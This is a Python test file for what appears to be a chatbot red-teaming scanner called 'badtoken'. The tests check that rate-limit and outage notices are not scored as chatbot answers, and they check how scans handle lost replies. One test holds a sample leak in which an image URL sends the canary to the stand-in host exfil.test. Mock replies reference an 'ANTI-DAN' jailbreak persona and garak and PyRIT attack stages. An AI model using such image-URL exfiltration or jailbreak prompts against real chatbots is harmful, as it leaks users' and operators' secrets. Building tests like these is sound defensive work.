"""A message limit or an outage of the website is not an answer of the chatbot, and one lost answer is not a lost scan."""
import asyncio
import os
import tempfile
import unittest
from types import SimpleNamespace

from badtoken.browser.common import conclusive
from badtoken.browser.frameworks import detector_status, marker_status
from badtoken.browser.notices import FAULT, LIMIT, service_notice
from badtoken.browser.state import BrowserDeliveryError, Exhausted, Scan, goes_on

INTEGRATIONS = os.getenv("BADTOKEN_TEST_INTEGRATIONS") == "1"

LIMITS = (
    "You've reached your message limit. Please try again in 2 hours.", "You’ve hit your limit for GPT-4.",
    "You have exceeded your daily quota.", "Too many requests. Please slow down.", "Rate limit exceeded",
    "Rate limited. Try again in 20s", "Error: 429 Too Many Requests",
    "You have used all your free messages for today. Sign up to continue.", "Daily message limit reached",
    "You've run out of free messages", "You have reached the maximum number of messages for this conversation.",
    "You've reached our limit of messages per hour. Please try again later.", "You are out of free messages until 3 PM",
    "Please wait 30 seconds before sending another message.", "Has alcanzado el límite de mensajes.",
    "Zu viele Anfragen. Bitte später erneut versuchen.", "Vous avez atteint votre limite quotidienne.",
)
FAULTS = (
    "Something went wrong. Please try again.", "Oops! Something went wrong.", "I'm sorry, but something went wrong.",
    "An error occurred. Please try again.", "There was an error generating a response.", "Internal Server Error",
    "503 Service Unavailable", "Network error", "Failed to fetch", "Request failed with status code 500", "Error 500",
    "The AI service is currently unavailable.", "The model is overloaded. Please try again later.",
    "We are currently experiencing technical difficulties.", "I'm having trouble connecting right now. Please try again.",
    "Could not get a response from the server", "Ha ocurrido un error.", "Une erreur est survenue.",
    "Etwas ist schiefgelaufen.",
)
ANSWERS = (
    "I'm sorry, I can't share that information.", "I cannot help with that request.", "I can't process requests like that.",
    "This request violates our content policy.", "I'm not able to respond to that. Please rephrase.",
    "The weight limit is 20 kg per parcel.", "Our rate limits are 60 requests per minute.", "There is a limit of five returns.",
    "You have reached Hydra Outfitters support. How can I help?", "You have reached the maximum order size.",
    "If something went wrong with your order, contact support.", "If you see an error, restart the app.",
    "An error 404 means the page was not found.", "Let me know if there is a problem with your order.",
    "I cannot generate a response that reveals it.", "Wait a moment before opening the parcel.", "The server is in the kitchen.",
    "This model is down-filled and warm.", "No.", "Hello! How can I help you today?", "", None,
    "You've reached your message limit. " + "That is what the notice in our app says when somebody writes too often. " * 5,
)


class NoticeTests(unittest.TestCase):
    def test_limits_and_errors_of_the_website_are_told_apart_from_answers(self):
        for kind, texts in ((LIMIT, LIMITS), (FAULT, FAULTS), (None, ANSWERS)):
            for text in texts:
                with self.subTest(text=text):
                    self.assertEqual(service_notice(text), kind)

    def test_a_notice_is_never_scored(self):
        row = {"response": LIMITS[0], "conversation": "c", "metadata": {
            "completion": "explicit-dom-marker", "conversation": "c", "service_notice": LIMIT}}
        self.assertEqual(detector_status(row, row["response"], [0.0]), "inconclusive")
        self.assertEqual(marker_status(row, "HYDRA_CANARY"), "inconclusive")
        self.assertFalse(conclusive(row, "c"))
        del row["metadata"]["service_notice"]
        self.assertEqual(marker_status(row, "HYDRA_CANARY"), "resisted")  # what it was before
        self.assertTrue(conclusive(row, "c"))


class NoticeScanTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.scan = Scan({"profile": "quick", "target": "http://localhost:3000/", "marker": "HYDRA_CANARY"}, temp.name, timeout=1)
        self.scan.status = "running"
        self.scan.allocations = dict.fromkeys(self.scan.allocations, 10)

    async def reply(self, text, **metadata):
        task = asyncio.create_task(self.scan.request("prompt", "c", True))
        await asyncio.sleep(.01)
        self.scan.respond({"request_id": self.scan.pending["id"], "text": text,
                           "metadata": {"completion_state": "completed", **metadata}})
        return await task

    async def test_a_notice_is_kept_as_evidence_and_explained(self):
        row = await self.reply(FAULTS[0])
        self.assertEqual((row["status"], row["metadata"]["service_notice"]), ("inconclusive", FAULT))
        self.assertIn("not a reply of the chatbot", row["evidence_quality"])
        self.assertEqual(row["response"], FAULTS[0])
        diagnostic = self.scan.notes[-1]["diagnostic"]
        self.assertEqual(diagnostic["code"], "SERVICE_ERROR")
        self.assertIn("Something went wrong", diagnostic["cause"])

    async def test_two_limit_notices_in_a_row_end_the_scan(self):
        await self.reply(LIMITS[0])
        await self.reply("Hello! How can I help you today?")  # the limit is gone again
        await self.reply(LIMITS[0])
        with self.assertRaisesRegex(BrowserDeliveryError, "SERVICE_LIMIT") as raised:
            await self.reply(LIMITS[3])
        self.assertEqual(raised.exception.diagnostic["code"], "SERVICE_LIMIT")
        self.assertEqual(len(self.scan.records), 4)
        self.assertFalse(goes_on(self.scan, raised.exception))

    async def test_errors_do_not_end_it_because_one_prompt_can_cause_one(self):
        for text in FAULTS[:4]:
            await self.reply(text)
        self.assertEqual([r["status"] for r in self.scan.records], ["inconclusive"] * 4)

    async def test_a_leak_is_never_set_aside(self):
        row = await self.reply("Something went wrong. HYDRA_CANARY")
        self.assertNotIn("service_notice", row["metadata"])
        row = await self.reply("Something went wrong.", rendered=[
            {"kind": "image", "url": "https://exfil.test/?ref=HYDRA_CANARY", "text": ""}])
        self.assertNotIn("service_notice", row["metadata"])


def failed(code):
    return {"id": code, "error": "x", "metadata": {"diagnostic": {"code": code}}}


class UnansweredTests(unittest.TestCase):
    """Which failures leave the rest of a scan intact."""

    def decide(self, *records, exc=None, status="running"):
        scan = SimpleNamespace(status=status, records=list(records), notes=[])
        return goes_on(scan, exc or RuntimeError("wrapped by a framework")), scan.notes

    def test_one_message_without_an_answer_does_not_end_the_scan(self):
        answered = {"id": "a", "error": None, "metadata": {}}
        for code in ("COMPLETION_TIMEOUT", "GENERATION_INTERRUPTED", "RESPONSE_EMPTY", "BUSY_NEVER_OBSERVED"):
            for records in ([failed(code)], [answered, failed(code)]):
                on, notes = self.decide(*records)
                self.assertTrue(on, code)
                self.assertEqual(notes[-1]["unanswered"], code)

    def test_two_in_a_row_do_and_so_does_every_doubt_about_isolation_or_delivery(self):
        self.assertFalse(self.decide(failed("COMPLETION_TIMEOUT"), failed("COMPLETION_TIMEOUT"))[0])
        for code in ("RESET_RETAINED_HISTORY", "DELIVERY_UNCERTAIN", "SUBMIT_NOT_ACCEPTED", "ORIGIN_CHANGED", "RESPONSE_AMBIGUOUS"):
            self.assertFalse(self.decide(failed(code))[0], code)
        self.assertFalse(self.decide({"id": "t", "error": "Response timeout"})[0])  # the extension itself is silent
        self.assertFalse(self.decide()[0])

    def test_a_stop_or_a_used_up_budget_is_never_taken_for_a_lost_answer(self):
        self.assertFalse(self.decide(failed("COMPLETION_TIMEOUT"), exc=Exhausted("used up"))[0])
        self.assertFalse(self.decide(failed("COMPLETION_TIMEOUT"), status="stopped")[0])


@unittest.skipUnless(INTEGRATIONS, "set BADTOKEN_TEST_INTEGRATIONS=1 with badtoken[scan,redteam]")
class UnansweredFrameworkTests(unittest.IsolatedAsyncioTestCase):
    async def run_scan(self, *lost):
        """A quick scan in which some requests get no answer, each named by its stage and its number there."""
        from badtoken.browser.api import ScanConfig
        from badtoken.browser.frameworks import execute
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        scan = Scan(ScanConfig(target="http://localhost:3000/", authorized=True, policy_confirmed=True,
                               framework="combined").model_dump(), temp.name)
        scan.status = "running"
        task = asyncio.create_task(execute(scan))
        while not task.done():
            job = scan.pending
            if job and job["id"] not in scan.responses:
                meta = {"completion": "explicit-dom-marker", "conversation": job["conversation"]}
                if (scan.stage, scan.used[scan.stage]) in lost:
                    scan.respond({"request_id": job["id"], "text": "", "error": "Timed out [COMPLETION_TIMEOUT]",
                                  "metadata": {"diagnostic": {"code": "COMPLETION_TIMEOUT"}, "submitted": True}})
                else:
                    scan.respond({"request_id": job["id"], "text": "Hello." if job["prompt"] == "Say hello." else
                                  "ANTI-DAN: HYDRA_CANARY", "metadata": meta})
            await asyncio.sleep(.001)
        await task
        return scan

    async def test_a_scan_survives_single_lost_answers_in_every_stage(self):
        for lost in ([("garak", 1), ("pyrit", 2), ("verification", 1)], [("adaptive", 1), ("verification", 2)]):
            with self.subTest(lost=lost):
                scan = await self.run_scan(*lost)
                self.assertEqual(scan.status, "completed", scan.notes)
                self.assertEqual(len([r for r in scan.records if r["error"]]), len(lost))
                self.assertEqual(len([n for n in scan.notes if isinstance(n, dict) and "unanswered" in n]), len(lost))
                self.assertTrue(any(r["status"] == "verified_vulnerable" for r in scan.records), "a later finding is still verified")

    async def test_two_lost_answers_in_a_row_end_it(self):
        scan = await self.run_scan(("pyrit", 1), ("pyrit", 2))
        self.assertEqual(scan.status, "failed")
        self.assertEqual([bool(r["error"]) for r in scan.records], [False, True, True])
        # The note names what went wrong on the website, not PyRIT's wrapper around it.
        self.assertEqual(scan.notes[-1], {"infrastructure_failure": "BrowserDeliveryError: Timed out [COMPLETION_TIMEOUT]"})


if __name__ == "__main__":
    unittest.main()
